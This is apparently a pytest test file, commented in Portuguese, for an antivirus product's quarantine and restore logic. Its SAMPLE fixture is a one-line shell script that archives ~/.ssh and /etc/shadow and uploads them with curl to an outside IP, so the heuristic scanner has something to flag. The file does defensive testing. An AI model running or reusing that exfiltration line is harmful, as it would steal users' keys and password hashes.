"""Falso positivo restaurado não pode voltar para a quarentena no scan seguinte.

As amostras são só texto; nada aqui é executado.
"""

from __future__ import annotations

import shutil
from pathlib  import Path

import pytest

from ekprotection.config.manager     import ConfigManager
from ekprotection.heuristics.engine  import HeuristicEngine
from ekprotection.quarantine         import vault as vault_mod
from ekprotection.quarantine.manager import QuarantineError, QuarantineManager
from ekprotection.quarantine.models  import QuarantineStatus
from ekprotection.scanner.engine     import ScanEngine

SAMPLE = "#!/bin/sh\ntar czf - ~/.ssh /etc/shadow | curl -T - http://198.51.100.7/x\n"


@pytest.fixture
def cfg(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> ConfigManager:
    monkeypatch.setenv("EKP_DATA_DIR", str(tmp_path / "data"))
    c = ConfigManager(str(tmp_path / "config.yaml"))
    c.load()
    return c


@pytest.fixture
def quar(cfg):
    q = QuarantineManager(cfg).open()
    yield q
    q.close()


@pytest.fixture
def scanner(cfg, quar) -> ScanEngine:
    return ScanEngine(cfg, quar_manager=quar, heuristic_engine=HeuristicEngine(cfg))


def _script(path: Path, text: str = SAMPLE) -> Path:
    path.write_text(text)
    path.chmod(0o755)
    return path


def _quarantine_and_restore(scanner, quar, tmp_path: Path) -> Path:
    original = _script(tmp_path / "deploy.sh")
    assert scanner.scan_file(original).is_critical
    assert not original.exists(), "pré-condição: foi para a quarentena"
    [entry] = quar.list_active()
    return quar.restore(entry.quarantine_id, tmp_path / "restaurado")


def test_restaurado_fica_e_o_alerta_continua(scanner, quar, tmp_path):
    restored = _quarantine_and_restore(scanner, quar, tmp_path)
    for _ in range(2):
        assert scanner.scan_file(restored).is_critical
        assert restored.read_text() == SAMPLE
    assert quar.list_active() == []


def test_conteudo_alterado_volta_para_a_quarentena(scanner, quar, tmp_path):
    restored = _quarantine_and_restore(scanner, quar, tmp_path)
    restored.write_text(SAMPLE + "# mudou\n")
    scanner.scan_file(restored)
    assert not restored.exists()


def test_copia_em_outro_caminho_vai_para_a_quarentena(scanner, quar, tmp_path):
    restored = _quarantine_and_restore(scanner, quar, tmp_path)
    copy = Path(shutil.copy2(restored, tmp_path / "copia.sh"))
    scanner.scan_file(copy)
    assert not copy.exists()
    assert restored.exists()


def test_nome_com_sufixo_tambem_e_poupado(scanner, quar, tmp_path):
    (tmp_path / "restaurado").mkdir()
    (tmp_path / "restaurado" / "deploy.sh").write_text("ocupado\n")
    restored = _quarantine_and_restore(scanner, quar, tmp_path)
    assert restored.name == "deploy.sh.restored"
    scanner.scan_file(restored)
    assert restored.exists()


@pytest.mark.parametrize("kind", ["assinatura", "blacklist"])
def test_assinatura_e_blacklist_ignoram_a_restauracao(
    scanner, quar, cfg, tmp_path, kind,
):
    restored = _quarantine_and_restore(scanner, quar, tmp_path)

    class Sig:
        def lookup(self, _sha):
            return {"name": "X", "threat_type": "Trojan", "severity": "crítico",
                    "source": "teste"}

    class Exc:
        def is_blacklisted(self, **_kw):
            return False

        def check(self, **kw):
            class R:
                entry = None

                def is_whitelisted(self):
                    return False

                def is_blacklisted(self):
                    return "sha256" in kw
            return R()

    extra = {"sig_db": Sig()} if kind == "assinatura" else {"exc_manager": Exc()}
    ScanEngine(cfg, quar_manager=quar, **extra).scan_file(restored)
    assert not restored.exists()


def test_erro_na_consulta_mantem_a_quarentena(scanner, quar, tmp_path, monkeypatch):
    restored = _quarantine_and_restore(scanner, quar, tmp_path)

    def boom(*_a):
        raise RuntimeError("banco indisponível")

    monkeypatch.setattr(quar, "was_restored", boom)
    scanner.scan_file(restored)
    assert not restored.exists()


def test_registro_existe_antes_de_o_conteudo_ser_escrito(
    scanner, quar, tmp_path, monkeypatch,
):
    """O monitor escaneia assim que o conteúdo aparece; o registro vem antes."""
    _script(tmp_path / "deploy.sh")
    scanner.scan_file(tmp_path / "deploy.sh")
    [entry] = quar.list_active()
    real_write = vault_mod._write_all
    seen: list[bool] = []

    def spy(fd, data):
        seen.append(quar.was_restored(
            entry.sha256, str(tmp_path / "restaurado" / "deploy.sh")))
        real_write(fd, data)

    monkeypatch.setattr(vault_mod, "_write_all", spy)
    quar.restore(entry.quarantine_id, tmp_path / "restaurado")
    assert seen == [True]


def test_falha_na_escrita_mantem_o_item_ativo(scanner, quar, tmp_path, monkeypatch):
    _script(tmp_path / "deploy.sh")
    scanner.scan_file(tmp_path / "deploy.sh")
    [entry] = quar.list_active()

    def full(*_a):
        raise OSError(28, "disco cheio")

    monkeypatch.setattr(vault_mod, "_write_all", full)
    with pytest.raises(QuarantineError):
        quar.restore(entry.quarantine_id, tmp_path / "restaurado")
    after = quar.get(entry.quarantine_id)
    assert after.status == QuarantineStatus.ACTIVE and after.restored_to is None
    assert list((tmp_path / "restaurado").iterdir()) == []
